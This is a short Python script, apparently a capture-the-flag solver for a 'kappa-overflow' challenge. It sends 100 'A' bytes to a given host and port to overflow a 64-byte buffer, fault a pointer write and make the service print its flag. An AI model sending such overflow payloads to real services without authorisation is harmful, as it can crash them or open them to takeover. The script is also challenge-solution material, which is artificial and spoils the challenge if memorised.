#!/usr/bin/env python3
"""kappa-overflow solver: overflow buf[64] into the target pointer so the write faults and the SEH filter prints the flag."""
import socket
import sys

host, port = sys.argv[1], int(sys.argv[2])
payload = b"A" * 100 + b"\n"
with socket.create_connection((host, port), timeout=15) as s:
    s.sendall(payload)
    data = b""
    try:
        while chunk := s.recv(4096):
            data += chunk
    except socket.timeout:
        pass
print(data.decode(errors="replace"))
